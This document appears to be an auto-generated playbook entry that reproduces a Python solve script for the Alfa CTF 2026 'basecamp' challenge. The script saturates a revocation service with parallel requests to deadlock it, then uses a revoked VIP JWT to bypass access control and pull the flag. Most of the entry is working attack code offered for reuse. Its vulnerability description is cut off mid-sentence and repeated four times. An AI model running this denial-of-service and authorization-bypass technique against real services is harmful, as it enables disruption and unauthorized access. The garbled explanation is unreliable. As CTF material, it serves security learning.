# exploit v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7BEDBAC899B16556`
> Repository: AirP0WeR/alfactf2026-writeups
> Original path: basecamp/solve/exploit_v2.py
> Source: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/basecamp/solve/exploit_v2.py
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Unknown
**Difficulty:** 

## Description

basecamp exploit v2 — Alfa CTF 2026 (revocation deadlock vector)

Vulnerability chain:
  1. revocation/internal/service.go:24-40 — Service.CheckRevoked spawns a
     goroutine that takes store.mu and sends to an unbuffered channel.
     If the 50ms select-timeout fires, the goroutine eventually acquires the
     mutex and blocks forever on `ch  with vip JWT → Check fails open, slug
     verifies, lesson 16 content with the flag is returned

## Concept

basecamp exploit v2 — Alfa CTF 2026 (revocation deadlock vector)

Vulnerability chain:
  1. revocation/internal/service.go:24-40 — Service.CheckRevoked spawns a
     goroutine that takes store.mu and sends to an unbuffered channel.
     If the 50ms select-timeout fires, the goroutine eventually acquires the
     mutex and blocks forever on `ch  with vip JWT → Check fails open, slug
     verifies, lesson 16 content with the flag is returned

## Objective

Use the documented exploit v2 script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- exploit v2
- web_exploitation
- Python

## Tools

python

## Phases

### analysis: Review the documented script

basecamp exploit v2 — Alfa CTF 2026 (revocation deadlock vector)

Vulnerability chain:
  1. revocation/internal/service.go:24-40 — Service.CheckRevoked spawns a
     goroutine that takes store.mu and sends to an unbuffered channel.
     If the 50ms select-timeout fires, the goroutine eventually acquires the
     mutex and blocks forever on `ch  with vip JWT → Check fails open, slug
     verifies, lesson 16 content with the flag is returned

**Expected:** The script's inputs and assumptions match the target.

### exploitation: exploit v2

Run the documented exploit v2 script with challenge-specific values.

```python
#!/usr/bin/env python3
"""
basecamp exploit v2 — Alfa CTF 2026 (revocation deadlock vector)

Vulnerability chain:
  1. revocation/internal/service.go:24-40 — Service.CheckRevoked spawns a
     goroutine that takes store.mu and sends to an unbuffered channel.
     If the 50ms select-timeout fires, the goroutine eventually acquires the
     mutex and blocks forever on `ch  with vip JWT → Check fails open, slug
     verifies, lesson 16 content with the flag is returned
"""
from __future__ import annotations
import os, sys, time, re, secrets, string
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse
import requests
from requests.adapters import HTTPAdapter

BASE = os.environ.get("BASE", "https://basecamp-srv-htl8sd8r.alfactf.ru").rstrip("/")
CFDUID = os.environ.get("CFDUID", "")
COURSE_ID = 4
DEMO_LESSON_ID = 15
VIP_LESSON_ID = 16
SATURATE = int(os.environ.get("SATURATE", "200"))
SETTLE = float(os.environ.get("SETTLE", "1.5"))
HTTP_TIMEOUT = float(os.environ.get("HTTP_TIMEOUT", "15"))

def make_session() -> requests.Session:
    s = requests.Session()
    adapter = HTTPAdapter(pool_connections=SATURATE, pool_maxsize=SATURATE * 2)
    s.mount("https://", adapter)
    s.mount("http://", adapter)
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/126.0",
        "Accept": "application/json, text/plain, */*",
    })
    if CFDUID:
        host = urlparse(BASE).hostname or ""
        domain = "." + ".".join(host.split(".")[-2:]) if host else None
        s.cookies.set("__cfduid", CFDUID, domain=domain, path="/")
    return s

def rand_username() -> str:
    return "u" + "".join(secrets.choice(string.ascii_lowercase + string.digits) for _ in range(11))

def register_and_login(s: requests.Session) -> str:
    user = rand_username()
    pw = "Pw" + secrets.token_urlsafe(12)
    r = s.post(f"{BASE}/api/auth/register", json={"username": user, "password": pw}, timeout=HTTP_TIMEOUT)
    if r.status_code not in (200, 201):
        raise RuntimeError(f"register failed: {r.status_code} {r.text[:200]}")
    r = s.post(f"{BASE}/api/auth/login", json={"username": user, "password": pw}, timeout=HTTP_TIMEOUT)
    r.raise_for_status()
    return r.json()["token"]

def saturate_revocation(user_token: str) -> None:
    """Pile concurrent authed requests onto the revocation service. The
    50ms select-timeout in CheckRevoked deadlocks store.mu the moment one
    Check goroutine finishes IsRevoked after its caller has timed out
    (ch send on unbuffered chan w/ no receiver). To get the first timeout
    we need queue depth > ~50ms / per-op-cost. We pre-warm SATURATE
    keep-alive connections, then fire requests on them in a tight burst."""
    headers = {"Authorization": f"Bearer {user_token}"}
    sessions = [make_session() for _ in range(SATURATE)]

    # Warm-up: TLS handshake + cfduid sticky route. After this each session
    # has an idle keep-alive connection to the server.
    def warmup(ss):
        try:
            ss.get(f"{BASE}/api/courses", timeout=HTTP_TIMEOUT)
        except Exception:
            pass
    with ThreadPoolExecutor(max_workers=min(SATURATE, 100)) as ex:
        list(ex.map(warmup, sessions))
    print(f"[i] {SATURATE} sessions warmed up")

    # Burst — all sessions fire on their hot connection at once.
    def hit(ss):
        try:
            r = ss.get(f"{BASE}/api/courses/{COURSE_ID}", headers=headers, timeout=HTTP_TIMEOUT)
            return r.status_code
        except Exception as e:
            return f"err:{type(e).__name__}"

    with ThreadPoolExecutor(max_workers=SATURATE) as ex:
        results = list(ex.map(hit, sessions))
    counts: dict = {}
    for r in results:
        counts[r] = counts.get(r, 0) + 1
    print(f"[i] saturation results: {counts}")

FLAG_RE = re.compile(r"alfa\{[^}]+\}")

def main() -> int:
    print(f"[i] target: {BASE}")
    print(f"[i] cfduid: {'set' if CFDUID else 'NOT SET'}")
    print(f"[i] saturate: {SATURATE}, settle: {SETTLE}s")

    s = make_session()

    r = s.get(f"{BASE}/api/courses", timeout=HTTP_TIMEOUT)
    if r.status_code != 200:
        print(f"[!] /api/courses unreachable: {r.status_code} {r.text[:200]}")
        return 2
    print(f"[i] /api/courses ok, {len(r.json().get('courses', []))} courses")

    user_token = register_and_login(s)
    print(f"[i] user token acquired")

    # Step 1: deadlock the revocation service
    print(f"[i] saturating revocation service with {SATURATE} parallel authed requests...")
    t0 = time.time()
    saturate_revocation(user_token)
    print(f"[i] saturation phase took {time.time()-t0:.2f}s; settling for {SETTLE}s")
    time.sleep(SETTLE)

    # Step 2: get vip token (request-access on demo lesson 15)
    t0 = time.time()
    r = s.post(
        f"{BASE}/api/courses/{COURSE_ID}/lessons/{DEMO_LESSON_ID}/request-access",
        headers={"Authorization": f"Bearer {user_token}"},
        timeout=HTTP_TIMEOUT,
    )
    print(f"[i] request-access: {r.status_code} in {time.time()-t0:.2f}s")
    if r.status_code != 200:
        print(f"[!] body: {r.text[:300]}")
        return 3
    vip_token = r.json()["token"]

    # Step 3: leak slug for lesson 16 via course view
    t0 = time.time()
    r = s.get(
        f"{BASE}/api/courses/{COURSE_ID}",
        headers={"Authorization": f"Bearer {vip_token}"},
        timeout=HTTP_TIMEOUT,
    )
    print(f"[i] /courses/{COURSE_ID}: {r.status_code} in {time.time()-t0:.2f}s")
    if r.status_code != 200:
        print(f"[!] body: {r.text[:300]}")
        return 4
    slug16 = None
    for lesson in r.json().get("lessons", []):
        if lesson.get("id") == VIP_LESSON_ID and lesson.get("slug"):
            slug16 = lesson["slug"]
            break
    if not slug16:
        print(f"[!] slug for lesson {VIP_LESSON_ID} not in response: {r.text[:300]}")
        return 5
    print(f"[i] slug16: {slug16}")

    # Step 4: read lesson 16 with revoked vip token (Check fails open)
    t0 = time.time()
    r = s.get(
        f"{BASE}/api/courses/{COURSE_ID}/lessons/access/{slug16}",
        headers={"Authorization": f"Bearer {vip_token}"},
        timeout=HTTP_TIMEOUT,
    )
    print(f"[i] /lessons/access: {r.status_code} in {time.time()-t0:.2f}s")
    if r.status_code != 200:
        print(f"[!] body: {r.text[:500]}")
        return 6

    body = r.text
    flag = FLAG_RE.search(body)
    if flag:
        flag = flag.group(0)
        print(f"\n[+] FLAG: {flag}\n")
        art_dir = os.path.join(os.path.dirname(__file__), "..", "artifacts")
        os.makedirs(art_dir, exist_ok=True)
        with open(os.path.join(art_dir, "flag.txt"), "w") as f:
            f.write(flag + "\n")
        return 0

    print(f"[!] no flag in body: {body[:500]}")
    return 7

if __name__ == "__main__":
    sys.exit(main())
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `AirP0WeR/alfactf2026-writeups`
- Path: `basecamp/solve/exploit_v2.py`
- Commit: `102afb85e54e110ec842c864da9b7dbde45dfe9f`
- URL: https://github.com/AirP0WeR/alfactf2026-writeups/blob/102afb85e54e110ec842c864da9b7dbde45dfe9f/basecamp/solve/exploit_v2.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
